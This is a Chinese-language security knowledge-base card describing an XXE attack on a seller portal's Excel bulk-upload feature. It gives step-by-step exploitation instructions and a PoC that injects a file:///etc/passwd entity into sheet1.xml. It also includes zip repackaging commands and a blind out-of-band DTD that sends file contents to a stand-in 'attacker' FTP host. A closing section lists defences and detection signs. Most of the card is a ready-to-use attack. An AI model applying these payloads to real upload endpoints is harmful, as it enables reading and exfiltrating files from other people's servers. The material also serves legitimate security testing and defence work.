---
id: web-generic-xxe-xlsx-bulk-upload-sheet-entity-cell-roundtrip
title: 电商卖家门户 XLSX 批量上传 XXE 回显链：解压 xl/worksheets/sheet1.xml 注入 DOCTYPE/ENTITY file:// 实体并替换单元格为 &body;，上传后重新下载生成的 Excel 在该单元格内回显 /etc/passwd
type: scenario
domain: web
path: web/generic/xxe
technique: xlsx-bulk-upload-sheet-xml-entity-cell-roundtrip-xxe
tags:
- xxe
- file-upload
- xlsx
- ooxml
- file-read
- inband
- seller-portal
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1301
  verified_at: '2026-12-15T10:46:31+08:00'
  notes: 已对照原文核对；全文与 15 张图（含 01/15 录屏 GIF、05 XXEserv 示例）一致，图 15 录屏可证上传回环后 G4 Offer description 单元格回显 /etc/passwd；dedup 最高候选为自身，docx app.xml 与 OOXML 容器上传卡均判 new，理由成立；原文所述 RCE/SSRF/DoS 均未确认，卡片仅保留已证实的 LFI；非组件类无版本字段；出处仅留在 staging verify.json notes。
url: /docs/web/generic/xxe/web-generic-xxe-xlsx-bulk-upload-sheet-entity-cell-roundtrip/
draft: false
kb_aliases:
- XLSX 上传 XXE
- Excel 批量上传 XXE 文件读取
- 卖家门户 Excel 导入 XXE
- sheet1.xml 实体注入
- xlsx 单元格回显 XXE
- 上传下载回环 XXE
---

## 一句话结论

带"Excel 批量导入/导出"闭环（下载模板 → 上传修改后的 xlsx → 查看报告/再下载）的业务，若服务端解析 xlsx 内 XML 时未禁用 DTD 与外部实体，则把 `xl/worksheets/sheet1.xml` 顶部插入 `<!ENTITY body SYSTEM "file:///etc/passwd">` 并把某个会被回显的文本单元格引用改为 `&body;`，重新打包上传后，再下载生成的库存 Excel，单元格里就是 `/etc/passwd` 内容——形成"上传→解析→导出"的无外带（in-band）任意文件读取。

## 原理

- XLSX（OOXML）本质是 ZIP 容器：`[Content_Types].xml`、`_rels/`、`docProps/`、`xl/workbook.xml` 以及 `xl/worksheets/sheet1.xml`（行/单元格数据，文本常经 sharedStrings 或 inline string 引用）。
- 卖家门户的批量上传流程一般是三步：1) 下载当前库存/商品的 Excel 模板 2) 上传修改后的 Excel 3) 查看处理报告。服务端会用 XML 解析器读上传的 xlsx 并保存商品字段（如 Offer description），步骤 1 的下载则由服务端把当前数据重新生成 Excel。
- 若解析器允许 DTD 与外部实体：`<!ENTITY body SYSTEM "file:///etc/passwd">` 在解析时把该实体替换为文件内容；单元格文本改为 `&body;` 后，字段值变成文件内容，被服务端保存；再走"下载"步骤重生成的 Excel 会把该值原样写入单元格——下载回来的文件就是回显通道，不需要 OOB。
- 上传点只校验扩展名/内容（xlsx 是合法 zip 即可），容器内部 XML 不受检查；解析发生在服务端，与浏览器无关。
- 目录枚举变体：把实体指向目录 `<!ENTITY body SYSTEM "file:///etc/">`，该解析器会把目录下文件名拼成一整个大字符串返回，可快速枚举服务器文件而无需猜文件名。
- 无回显场景（解析结果不落库、也下载不到）：改用外部 DTD + 参数实体，经 HTTP/FTP（如 XXEserv 这类 HTTP+FTP 捕获服务器）外带；FTP 对含特殊字符的字符串更稳。

## 触发条件

- 站点存在 Office 文档（xlsx）上传/导入功能，且服务端真正解析其中的 XML（批量上架、库存导入、报表导入等）。
- XML 解析器未禁用 DTD/外部实体（或仅过滤了个别部件）。
- 解析出的字段能再被攻击者读回（下载导出的 Excel、查看结果报告、商品页回显）——决定用 in-band 还是 OOB。
- 目标文件系统有可读敏感文件（`/etc/passwd`、应用配置、云元数据文件等）。

## 利用步骤

1. 找导入闭环：卖家/后台的"通过 Excel 管理"界面（下载模板 → 上传修改后的 Excel → 查看报告）。
2. 下载一份正常 xlsx 并解压，观察结构：`xl/worksheets/sheet1.xml`、`xl/sharedStrings.xml`（或 inline string）、`xl/workbook.xml` 等。
3. 选定一个会被回显又易改的文本字段（如商品描述所在的第 4 行 G 列单元格），确认其文本落在哪个 XML 部件/哪个字符串 id 上。
4. 在 `sheet1.xml` 的 XML 声明 `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>` 之后插入：
   ```xml
   <!DOCTYPE z [
   <!ELEMENT r ANY>
   <!ENTITY body SYSTEM "file:///etc/passwd">
   ]>
   ```
   并把该单元格文本（shared string 或 `<t>` 内容）替换为 `&body;`。
5. 重新压缩目录（保持 zip 结构与路径），把扩展名改回 `.xlsx`；通过"上传修改后的 Excel"步骤上传。
6. 回到第 1 步"下载 Excel"，打开下载的文件，查看该单元格：出现 `root:x:0:0:root:/root:/bin/bash:...` 即 XXE 文件读取成功。
7. 若要枚举文件：实体换成 `file:///etc/`（目录），下载结果中得到文件名大字符串；若字段不回显，改用外部 DTD + FTP/HTTP OOB（参数实体把 `%file;` 拼进 `ftp://attacker/%d;`）。

## PoC

xlsx 内 `xl/worksheets/sheet1.xml` 篡改示意（G4 为会被回显的文本单元格）：

```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE z [
<!ELEMENT r ANY>
<!ENTITY body SYSTEM "file:///etc/passwd">
]>
<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <sheetData>
    <row r="4">
      <c r="G4" t="inlineStr"><is><t>&body;</t></is></c>
    </row>
  </sheetData>
</worksheet>
```

打包上传：

```bash
unzip mijn_huidige_aanbod.xlsx -d x
# 编辑 x/xl/worksheets/sheet1.xml（注入 DOCTYPE/ENTITY 并把目标单元格文本改成 &body;）
cd x && zip -r ../mijn_huidige_aanbod-payload.xlsx . && cd ..
# 在门户"上传修改后的 Excel"处上传 payload；再回到"下载 Excel"步骤下载，打开查看该单元格
```

盲 XXE（无回显时）的外部 DTD 外带骨架：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE r [
<!ENTITY % a SYSTEM "http://attacker:80/dtds/sp2.dtd">
%a;
%c;
]>
<!-- 外部 DTD: <!ENTITY % d SYSTEM "file:///etc/passwd">
     <!ENTITY % c "<!ENTITY body SYSTEM 'ftp://attacker:21/%d;'>"> -->
```

## 变体与关联

- 变体：目录枚举 `<!ENTITY body SYSTEM "file:///etc/">` 让解析器返回目录文件名大字符串。
- 变体：盲 XXE + 外部 DTD + FTP/HTTP 捕获（XXEserv：HTTP 80 / FTP 21，记录 outbound、可看 `USER anonymous`/`PASS Java x.x` 等）；适用于解析结果无法回读的场景。
- 关联：[[web-generic-xxe-ooxml-container-upload]]（OOXML 容器上传 XXE 总览：docx/xlsx/pptx/odt/zip/PDF 载体与 DOCTYPE 注入位）；[[web-generic-xxe-docx-appxml-pages-entity-page-number-echo]]（docx app.xml Pages 页码回显绕过）；[[web-generic-xxe-svg-upload-inband-file-read]]（图片格式即 XML 的回显读文件）。
- 关联思路：任何文件上传（含图片）都可作 XXE 载体，可借助工具批量向各类 Office 文档的 XML 部件注入 payload 提高命中率。
- 边界：解析器禁用 DTD/外部实体时实体不展开或报错；字段值含特殊字符导致二次 XML 序列化失败时，先读短文件或改用 OOB。

## 检测与防御

- 防御：XML 解析器关闭 DTD/外部实体（禁用 DOCTYPE、`XMLConstants.ACCESS_EXTERNAL_DTD` 置空、secure processing）；上传 xlsx 先做 zip 结构检查，逐部件扫描/拒绝 `DOCTYPE`、`ENTITY`、`SYSTEM`；导入解析放无敏感文件、无出网的沙箱容器。
- 检测：上传的 xlsx 解包后 XML 部件含 `DOCTYPE`/`ENTITY`；上传接口响应/后台日志异常；服务器进程读取 `/etc/passwd` 等敏感路径，或出现指向外部主机的 DNS/HTTP/FTP 请求（尤其 `USER anonymous` 到陌生 FTP）。
- 排查：对上传目录的 Office 文档批量解包扫描 XML 部件；检查下载/导出结果中是否出现 `/etc/passwd` 样式内容。
